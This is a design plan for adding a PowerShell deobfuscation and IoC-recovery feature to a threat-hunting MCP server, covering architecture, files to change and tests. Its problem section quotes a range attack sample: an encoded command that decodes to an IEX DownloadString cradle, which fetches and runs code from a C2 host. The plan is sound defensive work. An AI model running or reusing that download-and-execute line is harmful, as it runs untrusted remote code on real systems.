# Deobfuscate encoded commands → recover hidden IoCs (DIY core + optional `chepy`)

**Date:** 2026-07-19
**Branch:** `feat/decode-encoded-iocs` (off `feat/cli-features`, so it carries the CLI-parity
spec `docs/superpowers/specs/2026-07-18-cli-mcp-parity-design.md` alongside this plan)
**Status:** planned → implementing
**Scope note:** This plan covers ONLY the deobfuscation/IoC-recovery feature. The CLI-parity
work described in the sibling spec is **out of scope** here and is not implemented.

---

## 1. Problem (proven, not hypothetical)

A live purple-team investigation against the CrowdSentinel range surfaced a real gap. A
PowerShell payload ran as:

```
powershell.exe -NoProfile -EncodedCommand VwByAGkAdABlAC0ATwB1AHQ...
```

which base64/UTF-16LE-decodes to:

```
Write-Output 'cs-range-20260719104319';
IEX (New-Object Net.WebClient).DownloadString('http://10.50.1.99/cs-range-20260719104319')
```

The C2 host `10.50.1.99` and the `cs-range-*` marker **only exist base64-encoded** in the
telemetry. Consequences observed live:

- `threat_hunt_search "*10.50.1.99*"` → **0 hits** (plaintext search can't match encoded bytes).
- `analyze_search_results` on the encoded hits → **`iocs_found: []`**. It correctly flags
  `T1027 (Encoded PowerShell)` via `attack_mapping.py` but **never decodes**, so it surfaces
  **zero** inner IoCs - no C2 IP, no URL, no marker.
- The decode/extract tools (`generate_iocs`, `extract_objects`, `decode_traffic`) are all
  **PCAP-only** (`pcap_path` arg); none decode an `-EncodedCommand` string from a log field.

Net: an analyst relying on the MCP tools alone sees "encoded PowerShell, 0 IoCs" and misses the
C2. The only reason the manual investigation got `10.50.1.99` right is that the LLM decoded the
base64 itself - a tool must not depend on that.

## 2. Decision & rationale - DIY core, optional `chepy`, no Node/CyberChef

- **90% of cases are stdlib-trivial:** `-EncodedCommand`/`-enc` → base64 → UTF-16LE;
  `FromBase64String`; `certutil -decode`; base64→gzip/deflate. Each is a few lines of
  `base64`/`zlib`/`codecs`/`binascii`. "Reputability" buys nothing for a base64 op - it's the
  same operation everywhere; CyberChef's value is breadth + Magic auto-detect, not correctness.
- **Node/CyberChef is the wrong weight class** for a pure-Python MCP server that also runs in
  CI/headless: a JS runtime + `cyberchef-server` is heavy install, big dep tree, more
  supply-chain surface, and per-call subprocess/HTTP latency. Rejected.
- **`chepy`** (pip-installable, pure-Python, mirrors CyberChef ops incl. XOR/gzip/magic) is the
  portable way to reach the long tail. Added as an **optional soft dependency**: the DIY core
  works with zero extra deps; `chepy` only augments coverage (XOR keys, exotic layers) when
  installed, and its absence degrades gracefully.

## 3. Architecture

```
event command_line ──► deobfuscate(text)  ─────────────► DeobResult
                         │  (src/clients/common/deobfuscate.py)   .layers[]   decoded strings
                         │  DIY core (stdlib) + optional chepy     .recipe[]   ["base64","utf-16le",...]
                         │                                         .combined   all decoded text joined
                         ▼
        ┌────────────────┴───────────────────────────────┐
        │ hook 1: _extract_iocs_from_events (ioc_analysis)│ ► IPs/URLs/domains from decoded text
        │ hook 2: _map_to_mitre_attack       (ioc_analysis)│ ► techniques from decoded text (T1105…)
        └──────────────────────────────────────────────────┘
        new MCP tool: decode_command / deobfuscate  (src/tools/ioc_analysis.py)
```

### 3.1 New module - `src/clients/common/deobfuscate.py` (DIY core)

Pure functions, no I/O, fully unit-testable.

```python
@dataclass(frozen=True)
class DeobLayer:      # one decode step
    recipe: str       # "base64→utf-16le", "gzip", "hex", "certutil", "chepy:magic"
    text: str         # decoded output of this layer

@dataclass(frozen=True)
class DeobResult:
    original: str
    layers: tuple[DeobLayer, ...]   # in decode order; empty if nothing decoded
    @property
    def decoded(self) -> bool: ...
    @property
    def combined_text(self) -> str: # original + all layer texts, for IoC/technique re-scan
    @property
    def recipe(self) -> list[str]:  # ["base64→utf-16le", ...] for the IR report

def deobfuscate(text: str, *, max_depth=4, max_output=1_000_000, use_chepy=True) -> DeobResult
```

DIY layers (tried in order, recursively up to `max_depth`):
1. **PowerShell `-EncodedCommand` / `-enc <b64>`** → base64 → try UTF-16LE then UTF-8.
2. **`FromBase64String("…")` / `[Convert]::FromBase64String`** → base64 → UTF-8/UTF-16LE.
3. **Bare long base64 token** (≥16 chars, valid alphabet, len%4==0) → base64 → printable check.
4. **base64 → gzip/zlib** (magic `1f 8b` / zlib header) → inflate → UTF-8.
5. **certutil `-decode`/`-encode`** markers → base64 of the referenced blob if inline.
6. **hex blobs** (`\x..`, `0x..`, contiguous hex ≥16) → bytes → printable.
7. **Optional `chepy` (soft import):** if `use_chepy` and `import chepy` succeeds, run a bounded
   `Chepy(text).magic()`-style pass for layers the DIY core didn't crack (XOR, rare encodings);
   tag results `chepy:<op>`. Absence → skipped silently.

**Safety (hostile input):** decode-only, never `eval`/execute; cap recursion (`max_depth`) and
total decoded bytes (`max_output`) to defuse decompression bombs; reject non-printable results
below a printable-ratio threshold so we don't emit binary garbage; wrap every decode in
try/except so a malformed blob yields "no layer", never an exception.

### 3.2 Hook 1 - `_extract_iocs_from_events` (`src/clients/common/ioc_analysis.py:132`)

After the existing command-line capture, for each command-line-bearing field
(`winlog.event_data.CommandLine`, `process.command_line`, `powershell.file.script_block_text`):

- run `deobfuscate(cmdline)`; if `result.decoded`:
  - extract **IPs / URLs / domains** from `result.combined_text` via a small regex set and add
    them as IoCs with provenance `field: "decoded:<origfield>"`, `decoded_recipe: result.recipe`.
  - add one `type:"decoded_commandline"` IoC carrying the decoded text (ttps priority) so the
    analyst sees what the wrapper hid.
- de-dupe against `seen` as today.

This is what finally makes `iocs_found` contain `10.50.1.99` + the URL + `cs-range-*`.

### 3.3 Hook 2 - `_map_to_mitre_attack` (`src/clients/common/ioc_analysis.py:209`)

The content-pattern scan (lines ~255–274 today) already reads `process.command_line` +
`winlog.event_data.CommandLine`. Extend the scanned text with `deobfuscate(...).combined_text`
so patterns match the **decoded** cradle → adds `T1105` (DownloadString/Net.WebClient),
`T1059.001`, `T1140`, keeping `T1027` on the wrapper. (`attack_mapping.py` already owns the
pattern table; we only widen the text it scans - the DownloadString/Net.WebClient patterns are
added there.)

### 3.4 New MCP tool - `decode_command` (`src/tools/ioc_analysis.py`)

```
decode_command(text: str, extract_iocs: bool = True) -> dict
  → { decoded: bool, recipe: [...], layers: [{recipe,text}], iocs: [...], techniques: [...] }
```

Thin wrapper delegating to a `search_client` method that calls `deobfuscate` + the existing
IoC/technique extractors on the decoded text. Lets an analyst decode an ad-hoc blob directly and
is the unit-of-work the auto-hook reuses.

## 4. Files touched

| File | Change |
|---|---|
| `src/clients/common/deobfuscate.py` | **new** - DIY core + optional `chepy` shim |
| `src/clients/common/ioc_analysis.py` | hook decode into `_extract_iocs_from_events` + `_map_to_mitre_attack`; add `decode_command` client method |
| `src/clients/common/attack_mapping.py` | add `DownloadString` / `Net.WebClient` → `T1105` content patterns (decoded-cradle signal) |
| `src/tools/ioc_analysis.py` | register `decode_command` MCP tool |
| `pyproject.toml` | add optional extra `deobf = ["chepy>=6"]` (NOT a core dep) |
| `tests/clients/test_deobfuscate.py` | **new** - unit tests (TDD) |
| `tests/clients/test_ioc_analysis_decode.py` | **new** - analyze_search_results now surfaces decoded IoCs/techniques |

## 5. Testing

**Unit (TDD, write first):**
- `-EncodedCommand <b64>` → decodes to the exact cradle; `recipe == ["base64→utf-16le"]`.
- `FromBase64String`, bare base64, base64→gzip, hex, certutil markers.
- Safety: depth cap, output cap (decompression-bomb blob truncates, no hang), non-printable
  rejected, malformed base64 → `decoded == False` (no exception).
- `chepy` path: skipped cleanly when `chepy` not importable (monkeypatch import to None).
- Integration: `analyze_search_results` on a doc whose `CommandLine` is the real encoded blob
  → `iocs_found` contains `10.50.1.99`, the URL, `cs-range-*`; techniques include `T1105`.

**Live (after unit green):** restart the MCP server on the range, call `analyze_search_results`
on the actual `*EncodedCommand*` hunt, assert `10.50.1.99` now appears in `iocs_found` and
`T1105` in techniques - i.e. the exact gap from §1 is closed end-to-end.

## 6. Non-goals
- No CLI-parity implementation (sibling spec) - docs only carried on this branch.
- No PCAP/network decode changes (`decode_traffic` et al. untouched).
- No execution/emulation of decoded content - decode + extract only.
